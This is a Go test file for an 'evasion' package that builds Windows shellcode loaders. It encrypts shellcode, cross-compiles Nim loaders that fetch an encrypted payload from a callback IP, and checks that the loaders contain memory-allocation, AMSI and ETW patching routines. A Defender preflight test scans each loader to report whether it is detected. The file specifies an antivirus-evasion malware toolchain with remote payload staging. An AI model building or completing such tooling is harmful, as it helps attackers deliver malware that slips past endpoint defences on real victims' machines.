package evasion

import (
	"context"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

type fakeCommandRunner struct {
	calls          []Command
	results        []CommandResult
	errs           []error
	writeOutputs   bool
	skipOutputFor  string
	emptyOutputFor string
}

func (f *fakeCommandRunner) Run(_ context.Context, command Command) (CommandResult, error) {
	f.calls = append(f.calls, command)
	index := len(f.calls) - 1
	var result CommandResult
	var err error
	if index < len(f.results) {
		result = f.results[index]
	}
	if index < len(f.errs) {
		err = f.errs[index]
	}
	if err == nil && result.ExitCode == 0 && f.writeOutputs {
		joined := strings.Join(command.Args, " ")
		for _, arg := range command.Args {
			if strings.HasPrefix(arg, "-o:") && (f.skipOutputFor == "" || !strings.Contains(joined, f.skipOutputFor)) {
				path := strings.TrimPrefix(arg, "-o:")
				data := []byte("compiled loader")
				if f.emptyOutputFor != "" && strings.Contains(joined, f.emptyOutputFor) {
					data = nil
				}
				if writeErr := os.WriteFile(path, data, 0o600); writeErr != nil {
					return result, writeErr
				}
			}
		}
	}
	return result, err
}

func loaderFixture(t *testing.T) (string, string) {
	t.Helper()
	root := t.TempDir()
	keysDir := filepath.Join(root, "keys")
	outputDir := filepath.Join(root, "out")
	if err := os.Mkdir(keysDir, 0o700); err != nil {
		t.Fatal(err)
	}
	encrypted, err := EncryptShellcode([]byte("loader fixture"), strings.NewReader(strings.Repeat("r", 48)))
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(keysDir, "crypto_keys.nim"), []byte(encrypted.NimModule), 0o600); err != nil {
		t.Fatal(err)
	}
	return keysDir, outputDir
}

func TestLoaderBuildArgumentsEnvironmentAndTemplates(t *testing.T) {
	keysDir, outputDir := loaderFixture(t)
	runner := &fakeCommandRunner{writeOutputs: true}
	compiler := &Compiler{Runner: runner, NimPath: "nim-test"}
	result, err := compiler.Build(context.Background(), BuildOptions{
		CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir, EnablePatches: true,
	})
	if err != nil {
		t.Fatalf("build: %v", err)
	}
	if result.PayloadURL != "https://192.0.2.10:443/payload.enc" {
		t.Fatalf("default payload URL = %q", result.PayloadURL)
	}
	if len(runner.calls) != 2 {
		t.Fatalf("compiler calls = %d, want 2", len(runner.calls))
	}
	for i, call := range runner.calls {
		if call.Name != "nim-test" || call.Dir != outputDir {
			t.Errorf("call %d name/dir = %q/%q", i, call.Name, call.Dir)
		}
		wantSource := result.RemoteSource
		if i == 1 {
			wantSource = result.LocalSource
		}
		if call.Args[len(call.Args)-1] != wantSource {
			t.Errorf("call %d project source is not final argv: %v", i, call.Args)
		}
		patchIndex, sourceIndex := -1, -1
		for index, arg := range call.Args {
			if arg == "-d:enablePatches" {
				patchIndex = index
			}
			if arg == wantSource {
				sourceIndex = index
			}
		}
		if patchIndex < 0 || patchIndex > sourceIndex {
			t.Errorf("call %d patch option must precede project source: %v", i, call.Args)
		}
		joined := strings.Join(call.Args, " ")
		for _, arg := range []string{"c", "-d:release", "-d:mingw", "--cpu:amd64", "--os:windows", "--gcc.exe:x86_64-w64-mingw32-gcc", "--gcc.linkerexe:x86_64-w64-mingw32-gcc", "-d:enablePatches"} {
			if !strings.Contains(joined, arg) {
				t.Errorf("call %d lacks %q: %s", i, arg, joined)
			}
		}
		if !containsString(call.Env, "ENABLE_PATCHES=1") {
			t.Errorf("call %d environment lacks ENABLE_PATCHES=1: %v", i, call.Env)
		}
	}
	for _, source := range []string{result.RemoteSource, result.LocalSource} {
		data, err := os.ReadFile(source)
		if err != nil {
			t.Fatal(err)
		}
		text := string(data)
		for _, capability := range []string{"decryptPayload", "NtAllocateVirtualMemory", "NtProtectVirtualMemory", "RtlQueueWorkItem", "AmsiScanBuffer", "EtwEventWrite"} {
			if !strings.Contains(text, capability) {
				t.Errorf("%s lacks real capability %q", source, capability)
			}
		}
	}
	remote, err := os.ReadFile(result.RemoteSource)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(remote), result.PayloadURL) || !strings.Contains(string(remote), "WinHttp") {
		t.Fatal("remote loader does not contain its URL and HTTPS download implementation")
	}
	local, err := os.ReadFile(result.LocalSource)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(local), "paramStr(1)") {
		t.Fatal("local loader does not read its encrypted payload path argument")
	}
	for _, output := range []string{result.RemoteLoader, result.LocalLoader} {
		info, err := os.Stat(output)
		if err != nil || info.Size() == 0 {
			t.Fatalf("output %s is missing or empty: %v", output, err)
		}
	}
}

func containsString(values []string, want string) bool {
	for _, value := range values {
		if value == want {
			return true
		}
	}
	return false
}

func TestLoaderMissingNimIsExplicit(t *testing.T) {
	keysDir, outputDir := loaderFixture(t)
	runner := &fakeCommandRunner{errs: []error{exec.ErrNotFound}}
	compiler := &Compiler{Runner: runner, NimPath: "nim"}
	_, err := compiler.Build(context.Background(), BuildOptions{CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir})
	if err == nil || !strings.Contains(err.Error(), "Nim compiler") {
		t.Fatalf("missing Nim error = %v", err)
	}
}

func TestLoaderZeroExitMissingOutputAndCompilerDiagnostics(t *testing.T) {
	keysDir, outputDir := loaderFixture(t)
	compiler := &Compiler{Runner: &fakeCommandRunner{}, NimPath: "nim"}
	_, err := compiler.Build(context.Background(), BuildOptions{CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir})
	if !errors.Is(err, ErrMissingOutput) {
		t.Fatalf("zero-exit missing-output error = %v", err)
	}

	runner := &fakeCommandRunner{results: []CommandResult{{ExitCode: 1, Stdout: "compiler stdout", Stderr: "compiler stderr"}}}
	compiler = &Compiler{Runner: runner, NimPath: "nim"}
	_, err = compiler.Build(context.Background(), BuildOptions{CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir})
	if err == nil || !strings.Contains(err.Error(), "compiler stdout") || !strings.Contains(err.Error(), "compiler stderr") {
		t.Fatalf("compiler diagnostics were hidden: %v", err)
	}
	if len(runner.calls) != 1 {
		t.Fatalf("local build ran after remote failure: %d calls", len(runner.calls))
	}
}

func TestLoaderRequiresTwoNonemptyOutputs(t *testing.T) {
	for _, test := range []struct {
		name   string
		runner *fakeCommandRunner
	}{
		{name: "missing local", runner: &fakeCommandRunner{writeOutputs: true, skipOutputFor: "loader_local.nim"}},
		{name: "empty remote", runner: &fakeCommandRunner{writeOutputs: true, emptyOutputFor: "loader_remote.nim"}},
		{name: "empty local", runner: &fakeCommandRunner{writeOutputs: true, emptyOutputFor: "loader_local.nim"}},
	} {
		t.Run(test.name, func(t *testing.T) {
			keysDir, outputDir := loaderFixture(t)
			compiler := &Compiler{Runner: test.runner, NimPath: "nim"}
			result, err := compiler.Build(context.Background(), BuildOptions{CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir})
			if !errors.Is(err, ErrMissingOutput) {
				t.Fatalf("result/error = %+v/%v", result, err)
			}
		})
	}
}

func TestLoaderRejectsStaleOutputsWhenCompilerWritesNothing(t *testing.T) {
	keysDir, outputDir := loaderFixture(t)
	if err := os.Mkdir(outputDir, 0o700); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"loader_remote.exe", "loader_local.exe"} {
		if err := os.WriteFile(filepath.Join(outputDir, name), []byte("stale executable"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	compiler := &Compiler{Runner: &fakeCommandRunner{}, NimPath: "nim"}
	result, err := compiler.Build(context.Background(), BuildOptions{CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir})
	if !errors.Is(err, ErrMissingOutput) {
		t.Fatalf("stale outputs produced result/error = %+v/%v", result, err)
	}
	if _, statErr := os.Lstat(filepath.Join(outputDir, "loader_remote.exe")); !os.IsNotExist(statErr) {
		t.Fatalf("stale remote output survived failed build: %v", statErr)
	}
}

func TestLoaderRemoteDownloadHasExplicitBoundedAllocation(t *testing.T) {
	keysDir, outputDir := loaderFixture(t)
	compiler := &Compiler{Runner: &fakeCommandRunner{writeOutputs: true}, NimPath: "nim"}
	result, err := compiler.Build(context.Background(), BuildOptions{CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir})
	if err != nil {
		t.Fatal(err)
	}
	source, err := os.ReadFile(result.RemoteSource)
	if err != nil {
		t.Fatal(err)
	}
	text := string(source)
	for _, required := range []string{"LOADER_MAX_PAYLOAD", "available > LOADER_MAX_PAYLOAD - used"} {
		if !strings.Contains(text, required) {
			t.Errorf("remote download lacks bound %q", required)
		}
	}
	check := strings.Index(text, "available > LOADER_MAX_PAYLOAD - used")
	allocation := strings.Index(text, "realloc(buffer, used + available)")
	if check < 0 || allocation < 0 || check > allocation {
		t.Fatalf("size check does not precede realloc:\n%s", text)
	}
}

func TestLoaderRepairsExistingKeyAndDirectoryPermissions(t *testing.T) {
	keysDir, _ := loaderFixture(t)
	outputDir := keysDir
	keysPath := filepath.Join(outputDir, "crypto_keys.nim")
	if err := os.Chmod(keysPath, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(outputDir, 0o755); err != nil {
		t.Fatal(err)
	}
	compiler := &Compiler{Runner: &fakeCommandRunner{writeOutputs: true}, NimPath: "nim"}
	if _, err := compiler.Build(context.Background(), BuildOptions{CallbackIP: "192.0.2.10", KeysDir: keysDir, OutputDir: outputDir}); err != nil {
		t.Fatal(err)
	}
	keyInfo, err := os.Stat(keysPath)
	if err != nil {
		t.Fatal(err)
	}
	if keyInfo.Mode().Perm() != 0o600 {
		t.Fatalf("key mode = %04o, want 0600", keyInfo.Mode().Perm())
	}
	dirInfo, err := os.Stat(outputDir)
	if err != nil {
		t.Fatal(err)
	}
	if dirInfo.Mode().Perm() != 0o700 {
		t.Fatalf("output directory mode = %04o, want 0700", dirInfo.Mode().Perm())
	}
}

func TestLoaderRejectsInvalidConfiguration(t *testing.T) {
	keysDir, outputDir := loaderFixture(t)
	compiler := &Compiler{Runner: &fakeCommandRunner{writeOutputs: true}}
	for _, options := range []BuildOptions{
		{CallbackIP: "not-an-ip", KeysDir: keysDir, OutputDir: outputDir},
		{CallbackIP: "192.0.2.10", PayloadURL: "http://example.test/payload.enc", KeysDir: keysDir, OutputDir: outputDir},
		{CallbackIP: "192.0.2.10", KeysDir: filepath.Join(keysDir, "missing"), OutputDir: outputDir},
	} {
		if _, err := compiler.Build(context.Background(), options); err == nil {
			t.Fatalf("invalid options accepted: %+v", options)
		}
	}
}

func TestEvasionDefenderLocalCommandStatusMapping(t *testing.T) {
	for _, test := range []struct {
		name       string
		result     CommandResult
		runErr     error
		goos       string
		wantStatus string
		wantError  bool
	}{
		{name: "clean", result: CommandResult{ExitCode: 0, Stdout: "scan clean"}, goos: "windows", wantStatus: "CLEAN"},
		{name: "detected", result: CommandResult{ExitCode: 2, Stdout: "threat found"}, goos: "windows", wantStatus: "DETECTED"},
		{name: "other nonzero", result: CommandResult{ExitCode: 1, Stderr: "scan failed"}, goos: "windows", wantError: true},
		{name: "start failure", runErr: errors.New("start failed"), goos: "windows", wantError: true},
		{name: "timeout", runErr: context.DeadlineExceeded, goos: "windows", wantError: true},
		{name: "unsupported OS", goos: "darwin", wantError: true},
	} {
		t.Run(test.name, func(t *testing.T) {
			runner := &fakeCommandRunner{results: []CommandResult{test.result}, errs: []error{test.runErr}}
			result, err := PreflightDefender(context.Background(), runner, test.goos, `C:\Users\Public\loader.exe`)
			if test.wantError {
				if err == nil {
					t.Fatalf("failure returned CLEAN-like success: %+v", result)
				}
			} else if err != nil || result.Status != test.wantStatus {
				t.Fatalf("result/error = %+v/%v", result, err)
			}
			if test.goos == "windows" {
				if len(runner.calls) != 1 {
					t.Fatalf("runner calls = %d", len(runner.calls))
				}
				call := runner.calls[0]
				wantArgs := []string{"-Scan", "-ScanType", "3", "-File", `C:\Users\Public\loader.exe`}
				if call.Name != `C:\Program Files\Windows Defender\MpCmdRun.exe` || fmt.Sprint(call.Args) != fmt.Sprint(wantArgs) {
					t.Fatalf("command = %q %v", call.Name, call.Args)
				}
			} else if len(runner.calls) != 0 {
				t.Fatal("unsupported host invoked local Defender")
			}
		})
	}
}
